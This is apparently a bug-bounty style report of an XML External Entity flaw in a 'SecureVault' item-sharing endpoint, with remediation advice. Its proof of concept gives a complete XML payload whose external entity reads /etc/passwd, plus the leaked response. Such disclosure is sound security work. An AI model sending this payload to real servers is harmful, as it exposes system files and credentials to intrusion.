## Title
SecureVault - XML External Entity (XXE) Injection and Local File Read in Vault Item Sharing

## Description
**Affected URL:** https://register.pwnedbox.site/index.php

An XML External Entity (XXE) injection vulnerability exists in the **Share Item** functionality (`POST /index.php`) on `register.pwnedbox.site`. When sharing a saved vault item, the backend accepts `application/xml` requests and parses the submitted `<share>` XML payload with external entity resolution enabled, echoing the evaluated `<item>`, `<recipient>`, and `<permission>` fields back inside the JSON response (`detail`). Because DTD processing and external entities are not disabled, an attacker can define a `SYSTEM` entity referencing local server files (`file:///etc/passwd`) to read sensitive files directly from the host filesystem.

## Steps to Reproduce
1. Log in to `https://register.pwnedbox.site/index.php`, click **Share** on a saved vault item (e.g., `GitHub`), enter a recipient email (`test@mail.com`), click **Share**, and intercept the `POST /index.php` `application/xml` request in Burp Suite.
2. Send the request to Burp Repeater and define a `DOCTYPE` declaration containing an external entity pointing to `file:///etc/passwd`, referencing `&payload;` inside the `<item>`, `<recipient>`, and `<permission>` XML elements.
3. Send the modified request and inspect the `HTTP/2 200 OK` JSON response to view the full contents of `/etc/passwd` reflected inside the `detail` string.

## POC (Proof of Concept)
**Target Endpoint:** `https://register.pwnedbox.site/index.php`

**HTTP Request:**
```http
POST /index.php HTTP/2
Host: register.pwnedbox.site
Cookie: PHPSESSID=d4f2c303e1a4c45d0f4a6a5220ecaec2
Content-Type: application/xml
Content-Length: 218

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
<share>
  <item>&payload;</item>
  <recipient>&payload;</recipient>
  <permission>&payload;</permission>
</share>
```

**HTTP Response Snippet:**
```json
{
  "status": "ok",
  "message": "Shared successfully",
  "detail": "Item 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n...' shared with root:x:0:0:root:/root:/bin/bash\n... (root:x:0:0:root:/root:/bin/bash\n...)"
}
```

**Visual Evidence:**
- SecureVault dashboard (`register.pwnedbox.site/index.php`) showing the **Share Item** modal submitting sharing parameters.
  <img width="1905" height="746" alt="image" src="https://github.com/user-attachments/assets/25673c39-140b-4cb3-850d-394d29fb7546" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with an external entity (`file:///etc/passwd`) inside `<share>` and receiving the contents of `/etc/passwd` reflected in the JSON `detail` response.
  <img width="1877" height="862" alt="image" src="https://github.com/user-attachments/assets/ce6690de-88a0-40aa-a277-febf5143dcee" /><br>


## Impact
Because the XML parser resolves arbitrary external entities and reflects parsed values in the API response:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files from the server filesystem, including `/etc/passwd`, application source code, database credentials, and environment configuration files.
- **Server-Side Request Forgery (SSRF):** Attackers can force the server to issue outbound HTTP/HTTPS requests to internal network services and cloud metadata endpoints.

## Remediation
1. **Disable External Entities and DTDs:** Configure the server-side XML parser to reject `DOCTYPE` declarations and disable external entity loading (e.g., setting `LIBXML_NONET` and disabling external entity resolution in PHP's `DOMDocument` / `SimpleXML` before parsing untrusted XML payloads).
2. **Adopt Safer Data Formats:** Use JSON (`application/json`) instead of XML for item sharing requests where XML document features are not required.
